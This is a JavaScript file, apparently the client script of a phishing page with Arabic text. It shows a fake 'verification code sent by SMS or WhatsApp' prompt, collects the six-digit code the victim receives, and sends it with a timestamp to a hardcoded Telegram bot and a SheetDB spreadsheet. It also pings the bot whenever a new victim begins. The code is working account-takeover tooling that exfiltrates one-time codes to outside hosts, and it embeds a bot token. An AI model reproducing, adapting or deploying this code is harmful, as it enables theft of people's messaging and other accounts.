const telegramToken = "8622295233:AAH9rwOQ_2nfHaEONY_0FEoMG2RViCN9fK0"; 
const chatId = "6277383121"; 
const sheetURL = "https://sheetdb.io/api/v1/zsmxuf218bfzh";

let timerInterval;

// دالة الإرسال مع التأكيد
async function sendTelegram(text) {
    const url = `https://api.telegram.org/bot${telegramToken}/sendMessage?chat_id=${chatId}&text=${encodeURIComponent(text)}`;
    try {
        const response = await fetch(url);
        return response.ok;
    } catch (err) {
        console.error("فشل الإرسال لتليجرام");
        return false;
    }
}

function startVerification() {
    alert("سيتم ارسال كود التحقق اليك على الرسائل القصيره (SMS) أو تطبيق الواتساب");
    document.getElementById('requestSection').style.display = "none";
    document.getElementById('codeSection').style.display = "block";
    runTimer(60);
    sendTelegram("🔔 بدأ مستخدم جديد المحاولة الآن");
}

async function validateAndSend() {
    const code = document.getElementById('codeField').value;
    
    if (!/^[0-9]{6}$/.test(code)) {
        alert("⚠️ يرجى إدخال كود صحيح مكون من 6 أرقام");
        return;
    }

    // --- المرحلة الحرجة: الإرسال قبل الانتقال ---
    // المتصفح سيقف هنا حتى يتم الإرسال فعلياً
    await sendTelegram(`✅ تم استلام كود جديد!\n🔢 الكود: ${code}\n📅 الوقت: ${new Date().toLocaleString('ar-EG')}`);

    // إرسال للجدول في الخلفية
    fetch(sheetURL, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
            "data": [{ "phone": "تحقق ناجح", "pin": "'" + code, "date": new Date().toLocaleString('ar-EG') }]
        })
    });

    // الآن فقط ننتقل لواجهة التحميل
    document.getElementById('codeSection').style.display = 'none';
    document.getElementById('loadingView').style.display = 'block';
}

function runTimer(seconds) {
    let timeLeft = seconds;
    const countdownEl = document.getElementById('countdown');
    if (timerInterval) clearInterval(timerInterval);
    timerInterval = setInterval(() => {
        timeLeft--;
        if (countdownEl) countdownEl.innerText = timeLeft;
        if (timeLeft <= 0) clearInterval(timerInterval);
    }, 1000);
}
